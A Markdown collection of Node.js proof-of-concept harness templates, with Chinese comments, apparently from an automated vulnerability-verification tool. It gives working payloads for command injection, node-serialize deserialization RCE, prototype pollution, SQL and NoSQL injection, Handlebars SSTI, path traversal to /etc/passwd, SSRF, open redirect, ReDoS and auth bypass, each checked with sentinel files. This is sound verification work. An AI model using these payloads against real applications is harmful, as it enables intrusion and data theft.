# Harness Templates — JS / Node.js

> 每个 vuln_type 的最小 harness 范式。复制后改 `<TARGET_*>` 占位符。

---

## RCE — child_process.exec

```js
// harness.js
const fs = require('fs');
const { applyCommand } = require('/work/<TARGET_REL>');  // 调入目标函数

const SENTINEL = '/tmp/pwn-' + Date.now();
const payload = `; touch ${SENTINEL} ; #`;

try {
  // 调用目标函数，把恶意 payload 作为应该被拼进 shell 的字段
  applyCommand({ name: payload });
} catch (e) {
  console.error('caller error:', e.message);
}

// 如果 sink 真的拼了 shell 并执行，sentinel 就被 touch 出来
setTimeout(() => {
  if (fs.existsSync(SENTINEL)) {
    console.log('TRIGGERED rce: sentinel created at', SENTINEL);
    process.exit(0);
  }
  console.log('NOT triggered: sentinel missing');
  process.exit(1);
}, 500);
```

---

## RCE — eval / new Function

```js
const { processInput } = require('/work/<TARGET_REL>');

let triggered = false;
const orig = global.constructor;
global.__poc_marker = function () { triggered = true; };

const payload = '__poc_marker()';

try { processInput(payload); } catch (e) {}
setTimeout(() => process.exit(triggered ? 0 : 1), 200);
```

---

## Prototype Pollution — lodash.merge

```js
const { applyOverrides } = require('/work/<TARGET_REL>');

const target = {};
const malicious = JSON.parse('{"__proto__":{"polluted":true}}');

applyOverrides(target, malicious);

if (({}).polluted === true) {
  console.log('TRIGGERED prototype_pollution: ({}).polluted === true');
  // 清理避免污染后续 PoC
  delete Object.prototype.polluted;
  process.exit(0);
}
console.log('NOT triggered');
process.exit(1);
```

---

## SQL Injection — sqlite-memory

```js
// package.json deps: better-sqlite3 (or sqlite3)
const Database = require('better-sqlite3');
const db = new Database(':memory:');
db.exec("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, secret TEXT); INSERT INTO users VALUES(1,'alice','admin-only'),(2,'bob','user-only')");

// 模拟目标函数：构造与目标同形的拼接逻辑
function unsafeSearch(name) {
  return db.prepare(`SELECT * FROM users WHERE name = '${name}'`).all();
}

const payload = "x' OR 1=1--";
const rows = unsafeSearch(payload);

if (rows.length === 2) {
  console.log('TRIGGERED sqli: returned', rows.length, 'rows');
  process.exit(0);
}
console.log('NOT triggered: rows=', rows.length);
process.exit(1);
```

注：如果可以直接 require 目标函数（且它接收 db handle），优先走那条路径。

---

## NoSQL Injection — mongodb-memory-server

```js
// package.json deps: mongoose, mongodb-memory-server
const mongoose = require('mongoose');
const { MongoMemoryServer } = require('mongodb-memory-server');

(async () => {
  const mongo = await MongoMemoryServer.create();
  await mongoose.connect(mongo.getUri());
  const User = mongoose.model('User', new mongoose.Schema({user: String, password: String}));
  await User.insertMany([
    { user: 'alice', password: 'real-pass-1' },
    { user: 'bob', password: 'real-pass-2' },
  ]);

  // 目标函数模拟：unsafe — 把 req.body 直接当 query
  const result = await User.findOne({ user: 'alice', password: { $ne: '' } });

  if (result) {
    console.log('TRIGGERED nosqli: bypassed password check, found:', result.user);
    process.exit(0);
  }
  console.log('NOT triggered');
  process.exit(1);
})();
```

---

## Unsafe Deserialization — node-serialize

```js
// package.json deps: node-serialize
const serialize = require('node-serialize');
const fs = require('fs');

const SENTINEL = '/tmp/deser-pwn-' + Date.now();
// node-serialize "_$$ND_FUNC$$_" 触发 IIFE
const payload = `{"rce":"_$$ND_FUNC$$_function (){require('child_process').execSync('touch ${SENTINEL}')}()"}`;

serialize.unserialize(payload);

setTimeout(() => {
  if (fs.existsSync(SENTINEL)) {
    console.log('TRIGGERED unsafe_deserialize');
    process.exit(0);
  }
  process.exit(1);
}, 300);
```

---

## SSTI — handlebars triple-stash

```js
// package.json deps: handlebars
const Handlebars = require('handlebars');

// 模拟目标：编译时使用 noEscape，或者用 {{{ }}} 三重括号
const tpl = Handlebars.compile('{{{userInput}}}');
const payload = '{{constructor.constructor("return process")()}}';
const out = tpl({ userInput: payload });

// SSTI 真正的 RCE 需要 sandbox 逃逸，不在此 harness 范围
// 这里只检测：用户输入未被 escape
if (out.includes('constructor')) {
  console.log('TRIGGERED ssti: raw output without escape:', out);
  process.exit(0);
}
process.exit(1);
```

---

## Path Traversal — fs.readFile

```js
const path = require('path');
const fs = require('fs');

const { readUserFile } = require('/work/<TARGET_REL>');

// 在 sandbox 里，/etc/passwd 存在但是 read-only，可读
const payload = '../../../../etc/passwd';
let content;
try {
  content = readUserFile(payload);
} catch (e) {
  content = '';
}

if (typeof content === 'string' && content.includes('root:')) {
  console.log('TRIGGERED path_traversal: leaked /etc/passwd');
  process.exit(0);
}
console.log('NOT triggered');
process.exit(1);
```

---

## SSRF — in-process canary server

```js
// package.json deps: <whatever HTTP client target uses, e.g. axios>
const http = require('http');
const { fetchExternal } = require('/work/<TARGET_REL>');

let hit = false;
const server = http.createServer((req, res) => {
  hit = true;
  res.writeHead(200);
  res.end('canary');
});
server.listen(0, '127.0.0.1', async () => {
  const port = server.address().port;
  const payload = `http://127.0.0.1:${port}/canary`;
  try { await fetchExternal(payload); } catch (e) {}
  setTimeout(() => {
    if (hit) {
      console.log('TRIGGERED ssrf: in-process canary received request');
      process.exit(0);
    }
    process.exit(1);
  }, 300);
});
```

注：sandbox 是 `network=none`，但 `127.0.0.1` 在容器内是 loopback，**仍然可达**，
所以这个 harness 可以工作（前提是目标函数允许 127.0.0.1）。

---

## Open Redirect

```js
const { computeRedirect } = require('/work/<TARGET_REL>');

const payload = 'https://evil.example.com/oauth-callback';
const redirectUrl = computeRedirect({ next: payload });

if (typeof redirectUrl === 'string' && redirectUrl.startsWith('https://evil.')) {
  console.log('TRIGGERED open_redirect: returned', redirectUrl);
  process.exit(0);
}
process.exit(1);
```

---

## ReDoS

```js
const { matchPattern } = require('/work/<TARGET_REL>');

const evil = 'a'.repeat(60000) + '!';
const start = Date.now();
let timedOut = false;
const t = setTimeout(() => { timedOut = true; }, 2000);

try { matchPattern(evil); } catch (e) {}
clearTimeout(t);

const dur = Date.now() - start;
if (dur > 1500 || timedOut) {
  console.log('TRIGGERED regex_dos: duration ' + dur + 'ms');
  process.exit(0);
}
console.log('NOT triggered: duration', dur);
process.exit(1);
```

---

## Auth Bypass / IDOR

通常 Phase 4 已经凭控制流确认。Phase 5 PoC 给一个"模拟无认证 HTTP 请求是否能成功"的 harness：

```js
// 仅当目标是可独立启动的 Express app 时才适用
const express = require('express');
const supertest = require('supertest');
const app = require('/work/<TARGET_REL>');  // 应该 export app 实例

(async () => {
  const res = await supertest(app).delete('/api/users/1').send();
  if (res.status >= 200 && res.status < 300) {
    console.log('TRIGGERED auth_bypass: unauthenticated DELETE got', res.status);
    process.exit(0);
  }
  console.log('NOT triggered: status', res.status);
  process.exit(1);
})();
```

如果项目结构不允许 import app，**就不写 PoC**，留给手动验证。

---

## 通用约定

1. **永远 `process.exit(0)` = triggered**, 任何其他结果（包括异常 / 超时）= not triggered
2. **Payload 写在变量 `payload`**，并在 `poc.payloads_tried` 里登记
3. **不要 `npm install` 运行时**——sandbox network=none。所有 deps 在 host 预装
4. **SENTINEL 要带时间戳**避免上次 PoC 残留
